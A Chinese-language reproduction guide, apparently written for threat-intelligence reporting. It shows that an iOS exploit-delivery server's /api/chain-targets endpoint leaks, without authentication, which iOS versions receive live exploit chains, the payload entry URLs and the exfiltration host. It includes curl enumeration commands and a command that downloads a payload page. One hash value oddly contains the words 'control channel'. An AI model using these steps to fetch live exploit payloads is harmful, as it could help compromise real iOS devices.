# GET /api/chain-targets 零鉴权下发漏洞链决策（复现手册）

## 0. 前置条件
- 目标 443 可达；**零账号 / 零 Cookie / 零 Authorization / 零 Referer**。
- **必须直连**：`curl --noproxy '*'`；桌面 Chrome UA；串行、间隔 ≥1s。
- 无需任何 iOS 设备或客户端交互——`ios` 只是普通 query 参数。

## 1. 主判据：单发取「作战决策」
```bash
H='https://<TARGET_HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" -D - \
  "$H/api/chain-targets?ios=17.2" -o chain_17_2.json
```
本次实测（200 / 919B，节选）：
```json
{"ok":true,"chain":"coruna","delivery_ok":true,"gated":false,"ios":"17.2",
 "reason":"coruna",
 "recommended_worker":"v1/35f84f903156092fae6f232cc79fcontrol channel88.html",
 "fallback_workers":["v1/35f84f903156092fae6f232cc79fcontrol channel88.html"],
 "entry_point":"/v1/static/35f84f903156092fae6f232cc79fcontrol channel88.html",
 "prepared":true,"usable_grade":"LIVE","usable_for_attempt":true,
 "exfil":{"host":"<TARGET_HOST>","http_port":80,"https_port":443}}
```
判据：200 + JSON 同时含 **chain / entry_point / exfil** 三组决策字段，即命中。
（注：`entry_point` 的文件名 hash 段随构建/投放批次轮换，**每次现取，勿抄死值**；实测值中该段原文含空格，实际请求按服务端返回原样 URL-encode。）

## 2. 全版本矩阵：一次枚举，不用猜
```bash
for v in 13.0 15.6 16.7 17.1 17.2 17.3 18.0 18.3 18.4 18.7.3 19.0 26.0 26.3 unknown; do
  printf '%-8s ' "$v"
  curl -sS --noproxy '*' -A "$UA" "$H/api/chain-targets?ios=$v" \
    | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d.get("chain"),d.get("usable_grade"),d.get("usable_for_attempt"),d.get("entry_point",""))'
  sleep 1
done
```
本次实测矩阵（14 个值，全部 200）：
| ios | chain | usable_grade | usable_for_attempt | entry_point |
|---|---|---|---|---|
| 13.0 | coruna | LIVE | true | /v1/static/35f84f...88.html |
| 15.6 | coruna | LIVE | true | 同上 |
| 16.7 | coruna | LIVE | true | 同上 |
| 17.1 | coruna | LIVE | true | 同上 |
| 17.2 | coruna | LIVE | true | 同上 |
| 17.3 | out_of_scope | DEAD | false | 空 |
| 18.0 | darksword | LIVE | true | /uu3_custom.js |
| 18.3 | darksword | LIVE | true | /uu3_custom.js |
| 18.4 | darksword | LIVE | true | 空（但 usable_for_attempt=true） |
| 18.7.3 | darksword | LIVE | true | /uu3_custom.js |
| 19.0 | darksword | LIVE | true | /uu3_custom.js |
| 26.0 | darksword | LIVE | true | /uu3_custom.js |
| 26.3 | darksword | LIVE | true | /uu3_custom.js |
| unknown | out_of_scope | DEAD | false | 空 |

用途：精确划出「哪些版本有活链、哪些是死档」，以及同一 chain 的载荷分发路径。

## 3. entry_point 匿名可取（载荷页）
```bash
# 用上一步实时返回的 entry_point 原值，不要手拼
curl -sS --noproxy '*' -A "$UA" -D - -o payload.html \
  "$H/v1/static/<entry_point_file>"
# 本次实测：200 / 51522B，cache-control: no-cache, no-store, must-revalidate
```
判据：200 + 体积 >10KB + HTML 首部含 `Cache-Control` 元标签，即载荷页可匿名下载。**只做只读取证，不执行/不投放。**

## 4. 边界与阴性对照（必须做，防「整站无鉴权」误判）
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}B\n' \
  "$H/api/operations/wallets?current=1&pageSize=1"
# 期望 401 + {"detail":"登录已过期，请重新登录"}
```
本次同域 26 个 `/api/operations/*` 与 `/api/admin/*` 全部 401，只有 `/api/chain-targets`（和文档面）匿名 200 → 说明该接口是**有意放在鉴权之外供设备端匿名调用**，不是整体失守。报告时必须写清这一边界。

## 5. 判据 / 证伪 / 常见失败
- **判据**：无凭据 `GET /api/chain-targets?ios=<v>` 返回 200 且含 `chain`/`entry_point`/`exfil`；换多个版本均 200 且值随版本变化（证明不是静态兜底）。
- **证伪**：
  1) 该接口返回 401/403 → 本条不成立；
  2) 任意 `ios` 值都返回同一响应且无 `chain`/`exfil` 字段 → 可能是 SPA 兜底页，先看 `Content-Type` 与 `ok` 字段；
  3) entry_point 404 或 302 到登录页 → 只能证明调度接口开放，不能证明载荷可取，需降级定级。
- **常见失败原因**：
  1) 走代理 → TLS EOF/000（`--noproxy '*'`）；
  2) `ios` 参数被 WAF 拦（用浏览器 UA、串行）；
  3) 把 `entry_point` 的 hash 段抄死（每次从响应现取）；
  4) 用 `unknown`/`17.3` 测试后误判「接口无数据」——这两个档位本来设计为 DEAD，必须换 17.2/18.4 阳性档位。

## 6. 影响
泄露「哪些 iOS 版本有活链、载荷 URL、回传主机/端口/tls/stats_url」，等于公开该投放体系的武器库目录；配合匿名可下载的链载荷页，可直接还原投放链路。不涉及业务数据读取，数据面仍受鉴权保护。